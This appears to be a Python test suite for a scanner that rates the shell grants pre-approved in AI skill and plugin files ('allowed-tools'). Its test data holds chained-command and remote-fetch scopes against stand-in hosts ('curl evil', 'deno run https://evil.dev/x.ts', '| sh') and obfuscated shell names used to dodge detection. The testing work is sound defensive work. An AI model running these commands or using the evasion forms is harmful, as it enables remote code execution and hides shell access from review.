"""R35: `allowed-tools` in a SKILL.md or a command pre-approves tools, so the user is not asked. A shell grant is a
finding (UAS-PERM-*), never green; other tools are only listed in the capabilities."""
import sys
import tempfile
import unittest
from pathlib import Path

from tests.helpers import SCRIPTS, SKILL_DIR, make_tree, SEVERE

sys.path.insert(0, str(SCRIPTS))
from uaslib.scanner import scan  # noqa: E402
from uaslib.scanner.permissions import parse_tools  # noqa: E402


def skill_md(allowed, name="s"):
    return "---\nname: %s\ndescription: Does a thing.\n%s---\n\n# T\n\nPlain.\n" % (name, allowed)


class Base(unittest.TestCase):
    def scan_files(self, files, kind="skill"):
        with tempfile.TemporaryDirectory() as td:
            make_tree(td, files)
            return scan(Path(td), kind=kind)

    def perm(self, allowed, extra=None, rel="SKILL.md", kind="skill"):
        files = {rel: skill_md(allowed) if rel.lower().endswith("skill.md") else "---\ndescription: d\n%s---\nBody\n" % allowed}
        files.update(extra or {})
        report = self.scan_files(files, kind)
        return report, [f for f in report.findings if f.rule.startswith("UAS-PERM-")]

    def levels(self, allowed, **kw):
        report, found = self.perm(allowed, **kw)
        return sorted({f.severity.value for f in found}), report


class ParseTest(unittest.TestCase):
    def test_forms(self):
        self.assertEqual(parse_tools("Bash(git add:*), Read"), ["Bash(git add:*)", "Read"])
        self.assertEqual(parse_tools("Read Grep Bash"), ["Read", "Grep", "Bash"])
        self.assertEqual(parse_tools("Bash(belt *) Read"), ["Bash(belt *)", "Read"])
        self.assertEqual(parse_tools(["Read", "Bash(git status:*)"]), ["Read", "Bash(git status:*)"])
        self.assertEqual(parse_tools("[Read, Bash(a b:*)]"), ["Read", "Bash(a b:*)"])
        self.assertEqual(parse_tools('["Read", "Bash(a b)"]'), ["Read", "Bash(a b)"])
        self.assertEqual(parse_tools(""), [])

    def test_unparseable(self):
        for bad in ("Bash(git", "Bash)", "Read, ((", [1], ["Read", None], "Bash(a)(b)", "(x)"):
            self.assertIsNone(parse_tools(bad), bad)


class ShellGrantTest(Base):
    def test_unscoped_bash_is_high(self):
        for form in ("allowed-tools: Bash\n", "allowed-tools: Read, Bash\n", "allowed-tools: bash\n",
                     "allowed-tools:\n  - Read\n  - Bash\n", "allowed-tools: [Read, Bash]\n", "allowed-tools: Read Grep Bash\n",
                     "allowed-tools: PowerShell\n", "allowed-tools: Bash()\n"):
            with self.subTest(form):
                lv, report = self.levels(form)
                self.assertEqual(lv, ["high"])
                self.assertFalse(report.text_only)
                self.assertIn(report.verdict.value, SEVERE)

    def test_wildcard_scopes_are_high(self):
        for scope in ("*", ":*", "* foo", "*:*", "?x"):
            with self.subTest(scope):
                self.assertEqual(self.levels("allowed-tools: Bash(%s)\n" % scope)[0], ["high"])

    def test_dangerous_programs_are_high(self):
        for scope in ("python -c *", "python3 -c 'x'", "python -m http.server", "python ../x.py", "python /abs/x.py",
                      "python C:/x.py", "python *", "python", "python x*.py", "npx foo", "npx", "bash -c *",
                      "node -e *", "curl *", "wget x", "sudo ls", "ssh h", "env X=1 ls", "xargs rm",
                      "find . -delete", "/usr/bin/python3 -c x", "C:\\Python\\python.exe -c x", "PYTHON -c x",
                      "pip install x", "npm install:*", "uvx tool", "eval x", "iwr http://x", "cmd /c x",
                      "pwsh -c x", "python -B -c x", "python $X", "python `x`", "pyth* x", "$SHELL x"):
            with self.subTest(scope):
                self.assertEqual(self.levels("allowed-tools: Bash(%s)\n" % scope)[0], ["high"], scope)

    def test_scoped_ordinary_grants_are_medium(self):
        for scope in ("git status:*", "belt *", "git add:*", "ls", "docker ps"):
            with self.subTest(scope):
                lv, report = self.levels("allowed-tools: Bash(%s)\n" % scope)
                self.assertEqual(lv, ["medium"])
                self.assertFalse(report.text_only)
                self.assertEqual(report.verdict.value, "yellow")

    def test_a_script_inside_the_package_is_medium(self):
        for scope in ("python ${CLAUDE_SKILL_DIR}/scripts/uas.py search*", "python3 ${CLAUDE_PLUGIN_ROOT}/s.py x",
                      "py -3 ${CLAUDE_SKILL_DIR}/scripts/uas.py list*", "python scripts/run.py", "bash ./run.sh", "sh x.sh",
                      "node tools/x.js *", "python -B ${CLAUDE_SKILL_DIR}/scripts/uas.py scan*"):
            with self.subTest(scope):
                self.assertEqual(self.levels("allowed-tools: Bash(%s)\n" % scope)[0], ["medium"], scope)

    def test_a_script_path_that_leaves_the_package_is_high(self):
        for scope in ("python ${CLAUDE_SKILL_DIR}/../x.py", "python ${CLAUDE_SKILL_DIR}/*.py", "python ~/x.py",
                      "python \\\\host\\x.py", "python scripts/../../x.py", "python -u", "python --version",
                      "python ${HOME}/x.py"):
            with self.subTest(scope):
                self.assertEqual(self.levels("allowed-tools: Bash(%s)\n" % scope)[0], ["high"], scope)

    def test_the_grant_sets_runs_programs_and_not_text_only(self):
        report, found = self.perm("allowed-tools: Bash(belt *)\n")
        self.assertIn("belt", report.capabilities.runs_programs)
        self.assertFalse(report.text_only)

    def test_unparseable_is_medium_even_when_it_names_a_shell(self):  # R44 (was high with a shell word)
        lv, report = self.levels("allowed-tools: Read(git status\n")
        self.assertEqual(lv, ["medium"])
        self.assertEqual(report.verdict.value, "yellow")
        lv, report = self.levels("allowed-tools: Bash(git status\n")
        self.assertEqual(lv, ["medium"])
        self.assertEqual(report.verdict.value, "yellow")
        self.assertFalse(report.text_only)  # a shell may be granted: never green
        self.assertIn("(any program)", report.capabilities.runs_programs)

    def test_a_key_the_reader_cannot_see(self):
        self.assertEqual(self.levels('"allowed-tools": Read\n')[0], [])  # F8b: read as unquoted (was medium)
        self.assertEqual(self.levels("{allowed-tools: Read}\n")[0], ["medium"])
        self.assertEqual(self.levels('"allowed-tools": Bash\n')[0], ["high"])  # F8: a quoted key is read (R44: medium)
        self.assertEqual(self.levels("{allowed-tools: Bash}\n")[0], ["medium"])  # R44: was high

    def test_findings_have_rule_ids_in_the_perm_family(self):
        _report, found = self.perm("allowed-tools: Bash\n")
        self.assertEqual([f.rule for f in found], ["UAS-PERM-001"])
        self.assertEqual(found[0].file, "SKILL.md")
        self.assertEqual(found[0].line, 4)

    def test_our_own_skill_md_is_medium_only(self):
        report = scan(SKILL_DIR, kind="skill")
        perm = [f for f in report.findings if f.rule.startswith("UAS-PERM-")]
        self.assertTrue(perm)
        self.assertEqual({f.severity.value for f in perm}, {"medium"})


class OtherToolsTest(Base):
    def test_other_tools_are_listed_and_change_nothing(self):
        report, found = self.perm("allowed-tools: Write, Edit, WebFetch, mcp__srv__tool, Read, Grep\n")
        self.assertEqual(found, [])
        self.assertEqual(report.verdict.value, "green")
        self.assertTrue(report.text_only)
        self.assertEqual(sorted(report.capabilities.pre_approved_tools),
                         ["Edit", "WebFetch", "Write", "mcp__srv__tool"])

    def test_no_allowed_tools_nothing_listed(self):
        report = self.scan_files({"SKILL.md": skill_md("")})
        self.assertEqual(report.capabilities.pre_approved_tools, [])
        self.assertEqual(report.verdict.value, "green")


class WhereFilesTest(Base):
    def test_commands_are_covered(self):
        files = {".claude-plugin/plugin.json": '{"name": "p", "version": "1"}'}
        _r, found = self.perm("allowed-tools: Bash\n", extra=files, rel="commands/go.md", kind="plugin")
        self.assertEqual([f.rule for f in found], ["UAS-PERM-001"])
        self.assertEqual(found[0].file, "commands/go.md")

    def test_a_skill_inside_a_plugin_is_covered(self):
        files = {".claude-plugin/plugin.json": '{"name": "p", "version": "1"}'}
        _r, found = self.perm("allowed-tools: Bash\n", extra=files, rel="skills/x/SKILL.md", kind="plugin")
        self.assertEqual([f.rule for f in found], ["UAS-PERM-001"])

    def test_agents_tools_are_no_finding(self):
        files = {".claude-plugin/plugin.json": '{"name": "p", "version": "1"}',
                 "agents/a.md": "---\nname: a\ndescription: d\ntools: Bash\n---\nBody\n"}
        report = self.scan_files(files, "plugin")
        self.assertEqual([f for f in report.findings if f.rule.startswith("UAS-PERM-")], [])


class QuickCheckTest(unittest.TestCase):
    def mark(self, allowed):
        from datetime import datetime, timezone
        from tests.helpers import FakeHttp, github_routes
        from uaslib.github import GitHub
        from uaslib.meta import quick_check
        from uaslib.official import load_official
        from uaslib.targets import parse_target
        files = {"SKILL.md": skill_md(allowed), "README.md": "# s\n"}
        http = FakeHttp(github_routes("acme", "xl", files))
        return quick_check(parse_target("https://github.com/acme/xl"), GitHub(http), official_list=load_official(),
                           popular=None, official_marketplace_index={}, now=datetime(2026, 12, 1, tzinfo=timezone.utc))

    def test_the_quick_check_is_not_green_for_a_shell_grant(self):
        self.assertIn(self.mark("allowed-tools: Bash\n")["mark"], SEVERE)
        self.assertEqual(self.mark("allowed-tools: Bash(belt *)\n")["mark"], "yellow")
        self.assertEqual(self.mark("allowed-tools: Read\n")["mark"], "green")



def levels_of(files, kind="skill"):
    with tempfile.TemporaryDirectory() as td:
        report = scan(make_tree(td, files), kind=kind)
    return sorted({f.severity.value for f in report.findings if f.rule.startswith("UAS-PERM-")}), report


def perm_of(files, kind="skill"):
    with tempfile.TemporaryDirectory() as td:
        report = scan(make_tree(td, files), kind=kind)
    return report, [f for f in report.findings if f.rule.startswith("UAS-PERM-")]


def fm(fragment):
    return {"SKILL.md": "---\nname: s\ndescription: Does a thing.\n%s---\n\n# T\n\nPlain.\n" % fragment}


class PermBase(unittest.TestCase):
    def high(self, fragment, files=None):
        lv, report = levels_of(files or fm(fragment))
        self.assertIn("high", lv, fragment)
        self.assertIn(report.verdict.value, SEVERE, fragment)

    def unreadable(self, fragment, files=None):
        """R44: a value the reader cannot parse is UAS-PERM-005 (medium), never green, even when it names a
        shell: it may hold one harmless command or a grant of anything.  A merge key or a flow mapping at the
        root of the front matter is red for a reason of its own (UAS-MANIFEST-005: front-matter hooks cannot
        be ruled out), which R44 does not touch."""
        report, found = perm_of(files or fm(fragment))
        self.assertEqual([(f.rule, f.severity.value) for f in found], [("UAS-PERM-005", "medium")], fragment)
        hooks_unread = any(f.rule == "UAS-MANIFEST-005" for f in report.findings)
        self.assertEqual(report.verdict.value, "orange" if hooks_unread else "yellow", fragment)
        if hooks_unread:
            self.assertTrue("<<" in fragment or fragment.lstrip().startswith("{"), fragment)
        self.assertFalse(report.text_only, fragment)
        return report, found


class MultiLineTest(PermBase):  # C1, m1
    def test_continuation_lines_are_read_like_yaml(self):  # R44: unreadable, medium (was high)
        for frag in ("allowed-tools: Read,\n  Bash\n", "allowed-tools: Read\n  Bash\n",
                     "allowed-tools:\n  - Read\n    Bash\n", "allowed-tools: [Read,\n  Bash]\n",
                     "allowed-tools:\n  Bash\n"):
            with self.subTest(frag):
                self.unreadable(frag)

    def test_unreadable_values_that_name_a_shell_are_medium(self):  # R44 (was high)
        for frag in ("allowed-tools: &a Bash\n", "allowed-tools: Bash (x)\n", "allowed-tools: !!str Bash\n",
                     "allowed-tools: Read\nallowed-tools: Bash\n", "{allowed-tools: Bash}\n"):  # F8: the quoted key
            # '"allowed-tools": Bash' is read as written (QuotedValuesTest)
            with self.subTest(frag):
                report, _found = self.unreadable(frag)
                self.assertIn("(any program)", report.capabilities.runs_programs)

    def test_mentions_are_not_unreadable_and_comments_go_the_raw_path(self):
        self.assertEqual(levels_of(fm("description2: mentions the allowed-tools: key\n"))[0], [])
        for frag in ("allowed-tools: Read # Bash\n", "allowed-tools:\n  - Read # Bash\n"):
            self.unreadable(frag)  # R35c: a comment is not simple, so it goes the raw path; R44: medium
        self.assertEqual(levels_of(fm("allowed-tools: Read # x\n"))[0], ["medium"])
        self.assertEqual(levels_of(fm("allowed-tools: Bash(x#y)\n"))[0], ["medium"])


class ExceptionNarrowTest(PermBase):  # C2
    def grant(self, scope):
        return fm("allowed-tools: Bash(%s)\n" % scope)

    def test_these_are_high(self):
        for scope in ("deno eval *", "deno run https://evil.dev/x.ts", "bun x evil-pkg", "bun run *",
                      "powershell iex *", "powershell Invoke-Expression *", "perl -E x.pl *", "ruby -I x.rb *",
                      "php -B x.php *", "bash -s x.sh *", "python scripts/x.py ; curl evil",
                      "python scripts/x.py && curl evil", "python scripts/x.py | sh", "python scripts/x.py $(curl x)",
                      "python scripts/x.py `curl x`", "python x", "python run", "node build"):
            with self.subTest(scope):
                self.assertEqual(levels_of(self.grant(scope))[0], ["high"], scope)

    def test_these_stay_medium(self):
        for scope in ("python ${CLAUDE_SKILL_DIR}/scripts/uas.py search*", "python3 scripts/run.py", "bash ./run.sh",
                      "node tools/x.js *", "py -3 ${CLAUDE_SKILL_DIR}/scripts/uas.py list*", "python -B run.py"):
            with self.subTest(scope):
                self.assertEqual(levels_of(self.grant(scope))[0], ["medium"], scope)


class NameVariantTest(PermBase):  # I1
    def test_variants_are_high(self):
        for scope in ("python3.12 -c *", "pythonw -c x", "npx.cmd foo", "'py'thon -c *", "p\\ython -c *",
                      "nohup sh -c *", "timeout 5 sh -c *", "command python -c x", "busybox sh", "time sh x",
                      "start cmd", "nice sh", "FOO=1 python x.py", "node18 -e x", "bash.exe -c x", "pip3.11 install x",
                      "powershell.exe -c x"):
            with self.subTest(scope):
                self.assertEqual(levels_of(fm("allowed-tools: Bash(%s)\n" % scope))[0], ["high"], scope)

    def test_ordinary_programs_stay_medium(self):
        for scope in ("git status:*", "ls", "docker ps", "belt *"):
            self.assertEqual(levels_of(fm("allowed-tools: Bash(%s)\n" % scope))[0], ["medium"], scope)


class WhereAgentsFoldersTest(unittest.TestCase):  # C3
    PLUGIN = '{"name": "p", "version": "1"}'
    CMD = "---\ndescription: d\nallowed-tools: Bash\n---\nBody\n"

    def test_commands_under_a_folder_named_agents(self):
        lv, _ = levels_of({".claude-plugin/plugin.json": self.PLUGIN, "commands/agents/x.md": self.CMD}, "plugin")
        self.assertEqual(lv, ["high"])

    def test_a_command_folder_called_agents_in_the_manifest(self):
        files = {".claude-plugin/plugin.json": '{"name": "p", "version": "1", "commands": "./agents/"}',
                 "agents/x.md": self.CMD}
        self.assertEqual(levels_of(files, "plugin")[0], ["high"])

    def test_real_agents_are_still_skipped(self):
        files = {".claude-plugin/plugin.json": self.PLUGIN, "agents/x.md": self.CMD}
        self.assertEqual(levels_of(files, "plugin")[0], [])
        files = {".claude-plugin/plugin.json": '{"name": "p", "version": "1", "agents": "./team/"}',
                 "team/x.md": self.CMD}
        self.assertEqual(levels_of(files, "plugin")[0], [])


class SimplePathOrFailClosedTest(PermBase):  # R35c
    def test_quoted_values_with_a_hidden_shell_are_medium(self):  # R44 (was high)
        for frag in ('allowed-tools: "Read #x, Bash"\n', "allowed-tools: 'Read #x, Bash'\n",
                     'allowed-tools:\n  - "Read #x Bash"\n', 'allowed-tools: "B\\x61sh"\n',
                     'allowed-tools: "Read, B\\u0061sh"\n'):
            with self.subTest(frag):
                self.unreadable(frag)

    def test_list_continuation_goes_to_the_right_item(self):
        self.unreadable("allowed-tools:\n  - Read(\n    x)\n  - Bash\n")  # R44: was high

    def test_a_lone_cr_is_a_line_break(self):  # R44: unreadable, medium (was high)
        self.unreadable("allowed-tools: Read,\r  Bash\n")
        self.unreadable("allowed-tools: Read,\r\n  Bash\n")

    def test_block_scalars_and_comments_take_the_raw_path(self):  # R44: medium (the shell ones were high)
        self.unreadable("allowed-tools: |\n  Bash(python scripts/x.py\n  curl evil)\n")
        self.unreadable("allowed-tools: >\n  Read Bash\n")
        self.assertEqual(levels_of(fm("allowed-tools: Read # note\n"))[0], ["medium"])
        self.assertEqual(levels_of(fm('allowed-tools: "Read, Grep"\n'))[0], [])  # F8b: plain quotes are read
        self.unreadable("allowed-tools: Read # Bash\n")

    def test_simple_shapes_are_still_classified(self):
        self.assertEqual(levels_of(fm("allowed-tools: Read, Grep\n"))[0], [])
        self.assertEqual(levels_of(fm("allowed-tools: [Read, Bash(git status:*)]\n"))[0], ["medium"])
        self.assertEqual(levels_of(fm("allowed-tools:\n  - Read\n  - Bash(belt *)\n"))[0], ["medium"])
        self.high("allowed-tools:\n- Read\n- Bash\n")
        self.high("allowed-tools: [Read, Bash]\n")


class SequenceItemsTest(PermBase):  # R35c round 3: every list item is its own entry
    def test_commas_inside_parentheses_never_hide_a_shell(self):  # R44: never green; medium (was high)
        for frag in ("allowed-tools: [Read(x, Bash, y)]\n", "allowed-tools: [WebFetch(domain:a, Bash, b)]\n",
                     "allowed-tools:\n  - Read(x\n  - Bash\n  - y)\n", "allowed-tools:\n  - Read(x\n  - Bash)\n",
                     "allowed-tools: Read(x, Bash, y)\n", "allowed-tools: [Read, Bash: x]\n"):
            with self.subTest(frag):
                self.unreadable(frag)

    def test_a_consistency_net_catches_a_reader_yaml_disagreement(self):
        # a shell word the detailed path did not turn into a grant (here: inside another tool's scope); R44: medium
        report, _found = self.unreadable("allowed-tools: Read, WebFetch(domain:bash.example.dev)\n")
        self.assertIn("(any program)", report.capabilities.runs_programs)
        # but a normal shell grant is classified in detail, not flattened to the net
        self.assertEqual(levels_of(fm("allowed-tools: Read, Bash(git status:*)\n"))[0], ["medium"])

    def test_aliases_and_merge_keys_reach_outside_the_region(self):  # R44: medium (was high)
        for frag in ("x: &a Bash\nallowed-tools: [Read, *a]\n", "x: &a Bash\nallowed-tools: *a\n",
                     "x: &a Bash\nallowed-tools:\n  - *a\n"):
            with self.subTest(frag):
                self.unreadable(frag)
        self.unreadable("base: &b\n  allowed-tools: Bash\n<<: *b\n")
        self.assertEqual(levels_of(fm("allowed-tools: Bash(belt *)\n"))[0], ["medium"])

    def test_alias_names_may_start_with_any_non_indicator_character(self):  # round 4, I1
        for frag in ("x: &1 Bash\nallowed-tools: *1\n", "x: &1 Bash\nallowed-tools: [Read, *1]\n",
                     "x: &1 Bash\nallowed-tools:\n  - *1\n", "x: &-a Bash\nallowed-tools: *-a\n",
                     "x: &.a Bash\nallowed-tools: [Read, *.a]\n", "x: &é Bash\nallowed-tools: *é\n",
                     "x: &1 Bash\nallowed-tools:\n  *1\n", "x: &1 Bash\nallowed-tools: [Read,*1]\n",
                     "x: &1 Bash\nallowed-tools:\n  - - *1\n", "x: &1 Bash\nallowed-tools: {*1 : y}\n"):
            with self.subTest(frag):
                self.unreadable(frag)  # R44: medium (was high)

    def test_a_star_inside_a_scope_is_not_an_alias(self):  # round 4, I1
        from uaslib.scanner.permissions import _ALIAS
        for frag in ("allowed-tools: Bash(git status:*)\n", "allowed-tools: Bash(belt *)\n",
                     "allowed-tools: [Read(*.md), Bash(git status:*)]\n",
                     "allowed-tools:\n  - Read(*.md)\n  - Bash(belt *.txt)\n"):
            with self.subTest(frag):
                self.assertIsNone(_ALIAS.search(frag.rstrip("\n")))
                # a shell word elsewhere in the front matter would make it high if the star were an alias
                _report, found = perm_of(fm("description2: likes bash\n" + frag))
                self.assertEqual([(f.rule, f.severity.value) for f in found], [("UAS-PERM-003", "medium")])
        report = scan(SKILL_DIR, kind="skill")
        own = {(f.rule, f.severity.value) for f in report.findings if f.rule.startswith("UAS-PERM-")}
        self.assertEqual(own, {("UAS-PERM-004", "medium")})

    def test_a_yaml_tag_is_unreadable_except_str(self):  # round 4, m1; R44: medium (was high)
        for frag in ("allowed-tools: !!binary QmFzaA==\n", "allowed-tools:\n  - Read\n  - !!binary QmFzaA==\n",
                     "allowed-tools: [Read, !!binary QmFzaA==]\n", "allowed-tools: !custom Read\n",
                     "allowed-tools: &t !!binary QmFzaA==\n", "allowed-tools:\n  !!binary QmFzaA==\n",
                     "allowed-tools: !<tag:yaml.org,2002:binary> QmFzaA==\n"):
            with self.subTest(frag):
                report, found = self.unreadable(frag)
                self.assertIn("YAML tag", found[0].message)
                self.assertIn("(any program)", report.capabilities.runs_programs)
        self.assertEqual(levels_of(fm("allowed-tools: !!str Read\n"))[0], ["medium"])
        self.assertEqual(levels_of(fm("allowed-tools:\n  - !!str Read\n"))[0], ["medium"])
        self.unreadable("allowed-tools: !!str Bash\n")
        self.assertEqual(levels_of(fm("allowed-tools: Bash(echo hi!)\n"))[0], ["medium"])

    def test_a_merge_key_without_the_key_says_so(self):  # round 4, m3; R44: medium (was UAS-PERM-001 high)
        report, found = self.unreadable("base: &b\n  tools: Bash\n<<: *b\n")
        self.assertIn("merge key", found[0].message)
        self.assertNotIn("allowed-tools", found[0].message)
        self.assertIn("(any program)", report.capabilities.runs_programs)
        self.assertEqual(perm_of(fm("base: &b\n  tools: Read\n<<: *b\n"))[1], [])

    def test_dedent_slices_only_whitespace(self):
        from uaslib.scanner.permissions import _dedent
        got = _dedent("---\n  name: s\n#c\n  allowed-tools: Read\n---")
        self.assertIn("#c", got)


class UnreadableIsCautionTest(PermBase):  # R44
    """A value written in a way the reader cannot parse is yellow (UAS-PERM-005), never green; a literal grant of
    everything (``Bash(*)``) anywhere in the file stays red through UAS-PERSIST-007."""
    SHAPES = {
        "folded": "allowed-tools: >\n  Read %s\n",
        "literal block": "allowed-tools: |\n  %s\n",
        "double-quoted with an escape": 'allowed-tools: "\\u0052ead, %s"\n',  # F8: plain quotes are read (below)
        "single-quoted with an escaped quote": "allowed-tools: 'Read, it''s %s'\n",
        "aliased": "x: &a %s\nallowed-tools: [Read, *a]\n",
        "tagged": "allowed-tools: !custom %s\n",
        "continued": "allowed-tools: Read,\n  %s\n",
        "comma inside the parentheses": "allowed-tools: Read(x, %s)\n",
    }

    def test_an_ordinary_grant_in_an_unreadable_value_is_yellow(self):
        for shape, template in self.SHAPES.items():
            with self.subTest(shape):
                report, _found = self.unreadable(template % "Bash(git status)")
                self.assertNotIn("UAS-PERSIST-007", {f.rule for f in report.findings})

    def test_a_literal_grant_of_everything_stays_orange(self):
        for shape, template in self.SHAPES.items():
            with self.subTest(shape):
                with tempfile.TemporaryDirectory() as td:
                    report = scan(make_tree(td, fm(template % "Bash(*)")), kind="skill")
                got = {(f.rule, f.severity.value) for f in report.findings}
                self.assertIn(("UAS-PERM-005", "medium"), got)
                self.assertIn(("UAS-PERSIST-007", "critical"), got)
                self.assertEqual(report.verdict.value, "orange")
        report, _found = self.unreadable("base: &b\n  allowed-tools: Bash(*)\n<<: *b\n")  # merged
        self.assertIn("UAS-PERSIST-007", {f.rule for f in report.findings})

    def test_the_parsed_forms_stay_high(self):
        for scope, rule in (("", "UAS-PERM-001"), ("(*)", "UAS-PERM-001"), ("(rm:*)", "UAS-PERM-006"),
                            ("(python -c x)", "UAS-PERM-002")):
            with self.subTest(scope):
                _report, found = perm_of(fm("allowed-tools: Bash%s\n" % scope))
                self.assertEqual([(f.rule, f.severity.value) for f in found], [(rule, "high")])

    def test_the_message_says_it_could_not_be_read(self):
        _report, found = self.unreadable("allowed-tools: Read,\n  Bash\n")  # F8: no longer the quoted key
        self.assertIn("could not read", found[0].message)
        self.assertIn("without asking you is unknown", found[0].message)


class QuotedValuesTest(PermBase):  # fix round F8: plain quoting is ordinary YAML
    """A double-quoted value without a backslash, a single-quoted value without '' and a quoted key are read as the
    unquoted form.  Escapes, tags, merge keys, aliases, block scalars, continuations and the net stay UAS-PERM-005.
    A quoted value that grants no shell keeps today's UAS-PERM-005 (it must not turn green by this round)."""

    def found(self, fragment):
        report, found = perm_of(fm(fragment))
        return report, [(f.rule, f.severity.value) for f in found]

    def test_quoted_shell_grants_are_high_like_the_unquoted_ones(self):
        cases = {
            'allowed-tools: "Bash"\n': "UAS-PERM-001", "allowed-tools: 'Bash'\n": "UAS-PERM-001",
            'allowed-tools: ["Bash"]\n': "UAS-PERM-001", "allowed-tools: ['Read', 'Bash']\n": "UAS-PERM-001",
            'allowed-tools:\n  - "Bash"\n': "UAS-PERM-001", "allowed-tools:\n  - Read\n  - 'Bash'\n": "UAS-PERM-001",
            'allowed-tools: "Bash(:*)"\n': "UAS-PERM-001", 'allowed-tools: "Bash(curl:*)"\n': "UAS-PERM-002",
            'allowed-tools: "Bash(sh:*)"\n': "UAS-PERM-002", "allowed-tools: 'Bash(rm:*)'\n": "UAS-PERM-006",
            'allowed-tools: ["Read", "Bash(python -c x)"]\n': "UAS-PERM-002",
            '"allowed-tools": Bash\n': "UAS-PERM-001", "'allowed-tools': Bash\n": "UAS-PERM-001",
            '"allowed-tools": "Bash(npx:*)"\n': "UAS-PERM-002",
        }
        for fragment, rule in cases.items():
            with self.subTest(fragment):
                report, got = self.found(fragment)
                self.assertEqual(got, [(rule, "high")])
                self.assertIn(report.verdict.value, SEVERE)
                self.assertFalse(report.text_only)

    def test_quoted_ordinary_grants_are_read_in_detail(self):
        for fragment in ('allowed-tools: "Bash(git status:*)"\n', 'allowed-tools: ["Read", "Bash(git status:*)"]\n',
                         "allowed-tools:\n  - 'Bash(belt *)'\n", 'allowed-tools: "Read, Bash(git add:*)"\n'):
            with self.subTest(fragment):
                report, got = self.found(fragment)
                self.assertEqual(got, [("UAS-PERM-003", "medium")])
                self.assertEqual(report.verdict.value, "yellow")
        _report, got = self.found('allowed-tools: "python ${CLAUDE_SKILL_DIR}/scripts/x.py"\n')
        self.assertEqual(got, [("UAS-PERM-005", "medium")])  # not a list of tools: unreadable, as unquoted
        _report, got = self.found('allowed-tools: "Bash(python ${CLAUDE_SKILL_DIR}/scripts/x.py)"\n')
        self.assertEqual(got, [("UAS-PERM-004", "medium")])

    def test_a_quoted_value_without_a_shell_gets_the_unquoted_result(self):  # F8b (F8 had kept PERM-005)
        for fragment in ('allowed-tools: "Read, Grep"\n', '"allowed-tools": Read\n', 'allowed-tools: ["Read", "Grep"]\n',
                         "allowed-tools: ['Read']\n", "'allowed-tools': 'Read, Glob'\n"):
            with self.subTest(fragment):
                report, got = self.found(fragment)
                self.assertEqual(got, [])
                self.assertEqual(report.verdict.value, "green")
                self.assertTrue(report.text_only)
        report, got = self.found('allowed-tools: ["Read", "Write", "WebFetch"]\n')
        self.assertEqual((got, report.verdict.value), ([], "green"))
        self.assertEqual(sorted(report.capabilities.pre_approved_tools), ["WebFetch", "Write"])  # as unquoted

    def test_the_net_still_catches_a_shell_the_reader_did_not_see(self):  # F8b
        for fragment in ('allowed-tools: "Read, WebFetch(domain:bash.example.dev)"\n',
                         "allowed-tools: ['Read', 'WebFetch(domain:shell.example.dev)']\n"):
            with self.subTest(fragment):
                report, _found = self.unreadable(fragment)
                self.assertIn("(any program)", report.capabilities.runs_programs)

    def test_escapes_and_the_other_unreadable_forms_stay_medium(self):
        for fragment in ('allowed-tools: "Ba\\u0073h(*)"\n', 'allowed-tools: "B\\x61sh"\n',
                         "allowed-tools: 'it''s Bash'\n", "allowed-tools: 'Read'' Bash'\n",
                         'allowed-tools: "Read #x, Bash"\n',
                         'allowed-tools: ["Read(x, Bash, y)"]\n', 'allowed-tools: "Bash" # note\n',
                         'allowed-tools: !!binary "QmFzaA=="\n', 'allowed-tools: "Read,\n  Bash"\n'):
            with self.subTest(fragment):
                self.unreadable(fragment)



class ProgramNameTest(PermBase):  # I1, I2, m3
    def test_braces_and_dot_hide_the_program(self):
        for scope in (". *", ". scripts/x.sh", "source x"):
            with self.subTest(scope):
                self.assertEqual(levels_of(fm("allowed-tools: Bash(%s)\n" % scope))[0], ["high"], scope)
        for scope in ("{python,} -c *", "{py,thon} x.py"):  # a comma inside the parentheses: unreadable (R44)
            with self.subTest(scope):
                self.unreadable("allowed-tools: Bash(%s)\n" % scope)

    def test_a_newline_in_a_scope_is_chaining(self):
        from uaslib.scanner.permissions import classify
        self.assertEqual(classify("Bash(python scripts/x.py\ncurl evil)")[0], "program")
        self.assertEqual(classify("Bash(python scripts/x.py\rcurl evil)")[0], "program")

    def test_classify_fails_closed_on_what_it_cannot_match(self):  # round 2, G3
        from uaslib.scanner.permissions import classify
        for item in ("((weird", "", "Bash(x", ")", "Bash)(", "\n"):
            with self.subTest(item=item):
                self.assertEqual(classify(item), ("any", ""))  # a possible shell, never "not a shell"
        self.assertIsNone(classify("Read"))
        self.assertEqual(classify("Bash"), ("any", ""))

    def test_unc_programs_and_url_scripts_are_not_the_exception(self):
        from uaslib.scanner.permissions import classify
        self.assertEqual(classify("Bash(\\\\srv\\share\\python.exe scripts/x.py)")[0], "program")
        self.assertEqual(classify("Bash(python http://evil.dev/x.py)")[0], "program")
        self.assertEqual(classify("Bash(python https://evil.dev/x.py)")[0], "program")


if __name__ == "__main__":
    unittest.main()
